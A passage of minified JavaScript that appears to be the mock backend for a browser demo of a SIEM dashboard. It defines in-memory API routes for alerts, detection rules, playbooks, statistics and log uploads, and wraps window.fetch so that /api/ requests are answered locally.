n.success?v.json(Ka(e(),n.data)):E(n.error)}),_.post(`/api/alerts/bulk`,async({request:t})=>{let n=l.safeParse(await O(t));if(!n.success)return E(n.error);let r=new Date().toISOString(),i=0;for(let t of e().alerts)n.data.ids.includes(t.id)&&(t.status=n.data.status,t.resolution=n.data.resolution??null,t.updatedAt=r,i+=1);return v.json({updated:i})}),_.get(`/api/alerts/:id`,({params:t})=>{let n=g.safeParse(t);if(!n.success)return E(n.error);let r=qa(e(),n.data.id);return r?v.json(r):T(404,`Not Found`,`No such alert.`)}),_.patch(`/api/alerts/:id`,async({params:t,request:n})=>{let r=g.safeParse(t);if(!r.success)return E(r.error);let i=ee.safeParse(await O(n));if(!i.success)return E(i.error);let a=e().alerts.find(e=>e.id===r.data.id);return a?(a.status=i.data.status,a.resolution=i.data.resolution??null,i.data.note!==void 0&&(a.note=i.data.note),a.updatedAt=new Date().toISOString(),v.json(a)):T(404,`Not Found`,`No such alert.`)}),_.get(`/api/rules`,({request:t})=>{let n=ve.safeParse(D(t));return n.success?v.json(Ja(e(),n.data)):E(n.error)}),_.get(`/api/rules/:id`,({params:t})=>{let n=Ye.safeParse(t);if(!n.success)return E(n.error);let r=e(),i=r.rules.find(e=>e.id===n.data.id);return i?v.json({rule:i,source:r.ruleSources.get(i.id)??``,waiting:ei(i),own:Oo(i.id)}):T(404,`Not Found`,`No such rule.`)}),_.get(`/api/rules/:id/playbook`,({params:t,request:n})=>{let r=Ye.safeParse(t);if(!r.success)return E(r.error);let i=tt.safeParse(D(n));if(!i.success)return E(i.error);let a=e().rules.find(e=>e.id===r.data.id);if(!a)return T(404,`Not Found`,`Rule not found`);let o=es(a,i.data.lang);return o?v.json(o):T(404,`Not Found`,`No playbook for this rule`)}),_.patch(`/api/rules/:id`,async({params:t,request:n})=>{let r=Ye.safeParse(t);if(!r.success)return E(r.error);let i=Ne.safeParse(await O(n));if(!i.success)return E(i.error);let a=e().rules.find(e=>e.id===r.data.id);if(!a)return T(404,`Not Found`,`No such rule.`);let{enabled:o,level:s}=i.data;if(o!==void 0&&(a.enabled=o),s!==void 0){let e=a.authorLevel??a.level;a.level=s??e,a.level===e?delete a.authorLevel:a.authorLevel=e}return v.json(a)}),_.get(`/api/stats/overview`,({request:t})=>{let n=Re.safeParse(D(t));return n.success?v.json(Za(e(),n.data)):E(n.error)}),_.get(`/api/attack`,({request:t})=>{let n=f.safeParse(D(t));return n.success?v.json(Qa(e(),n.data)):E(n.error)}),_.get(`/api/coverage`,()=>v.json(ri)),_.post(`/api/ingest/upload`,async({request:e})=>{let t=et.safeParse(D(e));if(!t.success)return E(t.error);if(!(e.headers.get(`content-type`)??``).startsWith(`text/plain`))return T(415,`Unsupported Media Type`,`Send text/plain.`);let n=await e.text();return new TextEncoder().encode(n).length>5242880?T(413,`Payload Too Large`,`The upload limit is 5 MB.`):v.json(ts(t.data.source,n))})]}var rs;function is(){return rs??=pr(),rs}function as(e){rs=e}var os=ns(is);function ss(e,{intervalMs:t=45e3,seed:n=7}={}){let r=Ln(n);return n=>{let i=setTimeout(()=>n.onOpen(),0),a=setInterval(()=>{let t=e(),i=b(r,t.alerts.filter(e=>e.level!==`informational`)),a=Date.now(),o=new Date(a).toISOString(),s={...i,id:zn(a,r),status:`new`,resolution:null,note:null,count:1,firstSeen:o,lastSeen:o,createdAt:o,updatedAt:o};t.alerts.unshift(s),t.alertEvents.set(s.id,t.alertEvents.get(i.id)??[]),n.onMessage(`alert.created`,JSON.stringify(s))},t);return{close:()=>{clearTimeout(i),clearInterval(a)}}}}var cs={today:2400,before:2300},ls=e=>_.get(`${$e}/rules/:id/playbook`,async({params:t,request:n})=>{let{lang:r}=tt.parse(D(n)),i=()=>T(404,`Not Found`,`No playbook for this rule`),a=is().rules.find(({id:e})=>e===t.id);if(!a)return i();let o=await e(`/ambar-siem/playbooks/${a.id}.json`);if(!o.ok)return i();let{playbooks:s,generated:c}=await o.json(),{id:l,title:u,author:d,url:f,license:p}=a,m={ruleId:l,lang:r,playbook:s[r],rule:{title:u,author:d,url:f,license:p},generated:c,ruleChanged:null};return v.json(m)});function us(){as(pr({ordinary:cs})),Or();let e=window.fetch.bind(window),t=[ls(e),...os];return window.fetch=async(n,r)=>{let i=new Request(n,r);return new URL(i.url).pathname.startsWith(`/api/`)?await lt(t,i)??new Response(null,{status:404}):e(i)},ss(is)}export{us as startDemo};